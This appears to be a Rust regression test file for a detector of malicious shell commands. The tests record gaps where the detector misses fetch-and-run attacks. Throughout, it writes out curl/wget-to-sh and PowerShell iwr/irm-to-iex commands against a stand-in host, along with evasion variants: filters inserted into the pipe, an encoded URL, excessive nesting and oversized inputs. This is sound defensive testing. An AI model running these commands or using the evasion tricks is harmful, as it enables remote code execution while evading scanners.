//! Regression tests for structural gaps found in `reboot/behavior-engine` at ae44c87.

use libminuki::{Severity, Verdict, inspect, inspect_document};
use std::time::{Duration, Instant};

const U: &str = "http://drop.example/a";

fn missed(cmds: &[String]) -> Vec<String> {
    cmds.iter()
        .filter(|c| inspect(c).severity < Severity::High)
        .cloned()
        .collect()
}

fn none(list: Vec<String>, what: &str) {
    assert!(list.is_empty(), "{what}:\n  {}", list.join("\n  "));
}

#[test]
fn control_plain_attacks_are_caught() {
    none(
        missed(&[
            format!("curl -s {U} | sh"),
            format!("curl -s {U} | cat | sh"),
            format!("curl -so a {U}; sh a"),
        ]),
        "missed",
    );
}

#[test]
fn control_harmless_commands_stay_quiet() {
    for c in [
        "curl -s https://api.example.com/d.json | jq .",
        "ls | sort | head",
    ] {
        assert!(inspect(c).severity < Severity::High, "{c}");
    }
}

/// v0.5.5 flags all of these.
#[test]
fn gap_a_filter_between_download_and_shell_hides_the_attack() {
    let filters = [
        "sed 's/x/y/'",
        "tr -d '\\r'",
        "grep -v '^#'",
        "awk 1",
        "head -c 99999",
        "tail -n +2",
        "xz -d",
        "zcat",
        "tac",
        "sort",
        "funzip",
        "dd",
    ];
    let mut cmds: Vec<String> = filters
        .iter()
        .map(|f| format!("curl -s {U} | {f} | sh"))
        .collect();
    cmds.push(format!("wget -qO- {U} | tr -d '\\r' > x.sh; sh x.sh"));
    none(missed(&cmds), "reported as safe");
}

/// PowerShell version of the same gap.
#[test]
fn gap_a_filter_between_download_and_iex_hides_the_attack() {
    none(
        missed(&[
            format!("iwr {U} | select -ExpandProperty Content | iex"),
            format!("irm {U} | Out-String | iex"),
        ]),
        "reported as safe",
    );
}

/// The engine should say "couldn't tell" at the very least. v0.5.5 flags all of these.
#[test]
fn gap_unresolved_download_address_is_reported_clean() {
    let cmds = [
        "u=$(echo uggc://qebc.rknzcyr/n | tr a-z n-za-m); curl -s $u | sh",
        "u=hZZttp://drop.example/a; curl -s ${u//Z/} | sh",
        "u=xhttp://drop.example/a; curl -s ${u:1} | sh",
    ];
    let clean: Vec<String> = cmds
        .iter()
        .filter(|c| inspect(c).verdict == Verdict::Clean)
        .map(|c| c.to_string())
        .collect();
    none(clean, "reported clean");
}

/// Limits that return silently instead of recording an uncertainty.
#[test]
fn gap_nesting_limit_is_reported_clean() {
    let c = format!("cmd /c cmd /c cmd /c cmd /c mshta {U}");
    assert_ne!(inspect(&c).verdict, Verdict::Clean, "{c}");
}

#[test]
fn gap_variable_limit_is_reported_clean() {
    let mut c: String = (0..70).map(|i| format!("a{i}=1\n")).collect();
    c.push_str(&format!("x='curl -s {U} | sh'\neval \"$x\""));
    assert_ne!(inspect(&c).verdict, Verdict::Clean);
}

#[test]
fn gap_parse_size_limit_is_reported_clean() {
    // 33,047 characters, so it fits in a GitHub comment, but more than 64 KiB of UTF-8.
    let d = format!("```sh\n# {}\ncurl -s {U} | sh\n```", "\u{e9}".repeat(33_000));
    assert!(d.chars().count() < 65_536);
    assert_ne!(inspect_document(&d).verdict, Verdict::Clean);
}

#[test]
fn gap_repeated_download_and_run_is_slow() {
    // 11 KB. Cost grows roughly with the fourth power or worse: 400 of each took 36 s in review.
    let d = format!(
        "```sh\n{}{}```",
        format!("curl -so a {U}\n").repeat(300),
        "sh a\n".repeat(300)
    );
    let t = Instant::now();
    inspect_document(&d);
    assert!(
        t.elapsed() < Duration::from_millis(500),
        "took {:?}",
        t.elapsed()
    );
}

/// A bug report with a log attachment and a sample config is closed and locked.
#[test]
fn gap_bug_report_with_config_and_attachment_is_flagged() {
    let d = "App crashes on start. Logs: https://github.com/user-attachments/files/123/logs.zip\n\
             ```yaml\ndb:\n  image: postgres\n  password: postgres\n```";
    let r = inspect_document(d);
    assert!(r.severity < Severity::High, "{}", r.summary);
}

/// Also flagged by v0.5.5. The script on the command line runs; the download is only its input.
#[test]
fn gap_download_used_as_data_is_flagged() {
    let api = "https://api.example.com/d.json";
    let bad: Vec<String> = [
        "python3 parse.py",
        "node format.js",
        "bash scripts/summarise.sh",
        "perl -ne 'print if /x/'",
    ]
    .iter()
    .map(|s| format!("curl -s {api} | {s}"))
    .filter(|c| inspect(c).severity >= Severity::High)
    .collect();
    none(bad, "harmless but flagged");
}

/// Also flagged by v0.5.5. Files are matched by name even when the folders differ.
#[test]
fn gap_same_file_name_in_another_folder_is_flagged() {
    let c = "curl -so /tmp/build.sh https://files.example.com/build.sh\n./scripts/build.sh";
    assert!(inspect(c).severity < Severity::High);
}
